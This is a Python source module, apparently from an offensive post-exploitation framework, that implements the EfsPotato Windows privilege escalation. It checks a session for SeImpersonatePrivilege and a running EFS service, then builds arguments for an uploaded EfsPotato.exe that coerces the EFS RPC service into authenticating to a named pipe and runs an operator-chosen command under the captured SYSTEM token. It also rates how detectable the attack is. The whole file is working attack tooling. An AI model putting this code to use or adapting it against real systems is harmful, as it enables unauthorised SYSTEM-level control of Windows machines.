"""
winxploit.modules.escalation.potato.ef_potato - EfsPotato
===========================================================

Implements the EfsPotato privilege escalation technique which abuses the
Encrypting File System (EFS) RPC interface (MS-EFSR) to coerce NTLM
authentication from a SYSTEM-level process for impersonation.

**Mechanism**: EfsPotato calls EFS RPC functions (such as
``EfsRpcOpenFileRaw``) on the local machine, targeting a named pipe
endpoint.  The EFS service authenticates to the pipe as SYSTEM, and the
captured token is impersonated to execute commands with elevated
privileges.

This technique is related to the PetitPotam attack but applied locally
for privilege escalation rather than remotely for NTLM relay.

Affected OS: Windows 10 (1607+), Windows 11, Windows Server 2016-2022.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class EfsPotato(PotatoModuleBase):
    """EfsPotato privilege escalation via EFS RPC (MS-EFSR) abuse.

    Coerces the local EFS service to authenticate to a controlled named
    pipe, then impersonates the captured SYSTEM token.  Partially
    mitigated by PetitPotam patches, but the local privilege escalation
    vector may still work on some configurations.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/ef_potato"
    description = (
        "EfsPotato -- Encrypting File System (MS-EFSR) RPC abuse "
        "for SYSTEM token impersonation"
    )
    authors = ["@zcgonvh", "Hackchive Labs"]
    references = [
        "https://github.com/zcgonvh/EfsPotato",
        "CVE-2021-36942",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (EfsPotato executable)",
        "EFS RPC call (MS-EFSR)",
        "Named pipe creation",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1607+)",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]

    variant_name = "ef_potato"
    variant_binary = "EfsPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="EFS_FUNCTION",
            description="EFS RPC function to call for coercion",
            option_type=OptionType.ENUM,
            required=False,
            default="EfsRpcOpenFileRaw",
            choices=[
                "EfsRpcOpenFileRaw",
                "EfsRpcEncryptFileSrv",
                "EfsRpcDecryptFileSrv",
                "EfsRpcQueryUsersOnFile",
            ],
        )
        self.register_option(
            name="PIPE_NAME",
            description="Custom named pipe name for token capture",
            option_type=OptionType.STRING,
            required=False,
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Verify SeImpersonatePrivilege and EFS service availability."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        try:
            # Check if EFS service is available
            stdout, _, _ = await self._exec(
                session, 'sc query EFS | findstr STATE'
            )
            if stdout and "RUNNING" in stdout.upper():
                return CheckResult.likely_vulnerable(
                    confidence=0.80,
                    details=(
                        "SeImpersonatePrivilege present and EFS service "
                        "is running.  EfsPotato should be effective."
                    ),
                )

            # EFS service may be stopped but startable
            stdout, _, _ = await self._exec(
                session, 'sc query EFS | findstr STATE'
            )
            if stdout and "STOPPED" in stdout.upper():
                return CheckResult.likely_vulnerable(
                    confidence=0.60,
                    details=(
                        "SeImpersonatePrivilege present.  EFS service is "
                        "stopped but may be startable on demand."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.50,
                details=(
                    "SeImpersonatePrivilege present.  "
                    "EFS service state could not be determined."
                ),
            )

        except Exception:
            return base_check

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build EfsPotato command-line arguments."""
        command = self.get_option("COMMAND")
        efs_func = self.get_option("EFS_FUNCTION")
        pipe_name = self.get_option("PIPE_NAME")

        args = [
            f'"{command}"',
        ]

        if efs_func and efs_func != "EfsRpcOpenFileRaw":
            args.append(f"-f {efs_func}")

        if pipe_name:
            args.append(f'-p "{pipe_name}"')

        return " ".join(args)
